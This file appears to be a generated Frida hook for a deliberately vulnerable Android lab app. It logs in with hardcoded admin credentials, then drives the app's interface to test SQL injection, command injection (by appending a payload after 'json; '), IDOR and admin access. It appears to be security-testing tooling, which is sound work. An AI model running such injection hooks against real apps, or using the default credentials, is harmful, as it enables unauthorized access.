// Generated hook for com.vulnlab.client (none technique)
// Login-first strategy: authenticate then test all vulnerable endpoints

var INJECTIONS = {
  MainActivity: function (payload) {
    Java.choose("com.vulnlab.client.ui.MainActivity", {
      onMatch: function (activity) {
        var Handler = Java.use("android.os.Handler");
        var Looper = Java.use("android.os.Looper");
        var EditText = Java.use("android.widget.EditText");
        var Button = Java.use("android.widget.Button");
        var String_ = Java.use("java.lang.String");
        var handler = Handler.$new(Looper.getMainLooper());

        var RunClass = Java.registerClass({
          name:
            "com.research.InjectMain_" + Math.floor(Math.random() * 1000000),
          implements: [Java.use("java.lang.Runnable")],
          methods: {
            run: function () {
              try {
                var cls = activity.getClass();

                // Step 1: Login first (required for authenticated endpoints)
                var uf = cls.getDeclaredField("etUsername");
                uf.setAccessible(true);
                var etU = Java.cast(uf.get(activity), EditText);
                etU.getText().clear();
                etU.getText().insert(0, String_.$new("admin"));

                var pf = cls.getDeclaredField("etPassword");
                pf.setAccessible(true);
                var etP = Java.cast(pf.get(activity), EditText);
                etP.getText().clear();
                etP.getText().insert(0, String_.$new("admin123"));

                var loginBtn = cls.getDeclaredField("btnLogin");
                loginBtn.setAccessible(true);
                Java.cast(loginBtn.get(activity), Button).performClick();

                // Step 2: SQL injection via search (V1)
                var sqf = cls.getDeclaredField("etSearchQuery");
                sqf.setAccessible(true);
                var etSq = Java.cast(sqf.get(activity), EditText);
                etSq.getText().clear();
                etSq.getText().insert(0, String_.$new(payload));

                var searchBtn = cls.getDeclaredField("btnSearch");
                searchBtn.setAccessible(true);
                Java.cast(searchBtn.get(activity), Button).performClick();

                // Step 3: Command injection via export format (V4)
                var ef = cls.getDeclaredField("etExportFormat");
                ef.setAccessible(true);
                var etEx = Java.cast(ef.get(activity), EditText);
                etEx.getText().clear();
                etEx.getText().insert(0, String_.$new("json; " + payload));

                var exportBtn = cls.getDeclaredField("btnExport");
                exportBtn.setAccessible(true);
                Java.cast(exportBtn.get(activity), Button).performClick();

                // Step 4: IDOR via profile access (V3)
                var tidField = cls.getDeclaredField("etTargetId");
                tidField.setAccessible(true);
                var etTid = Java.cast(tidField.get(activity), EditText);
                etTid.getText().clear();
                etTid.getText().insert(0, String_.$new("1"));

                var profileBtn = cls.getDeclaredField("btnGetProfile");
                profileBtn.setAccessible(true);
                Java.cast(profileBtn.get(activity), Button).performClick();

                // Step 5: Admin access (V2 JWT forgery test)
                var adminBtn = cls.getDeclaredField("btnAdminList");
                adminBtn.setAccessible(true);
                Java.cast(adminBtn.get(activity), Button).performClick();

                send(
                  JSON.stringify({
                    hook_type: "injection",
                    api_name: "MainActivity.all_injected",
                    payload: { payload: payload.substring(0, 80) },
                    ts: Date.now(),
                  }),
                );
              } catch (e) {
                Java.use("android.util.Log").d("VulnLab", e.toString());
                send(
                  JSON.stringify({
                    hook_type: "injection",
                    api_name: "MainActivity.error",
                    payload: { error: e.toString() },
                    ts: Date.now(),
                  }),
                );
              }
            },
          },
        });

        handler.post(RunClass.$new());
      },
      onComplete: function () {},
    });
  },
};
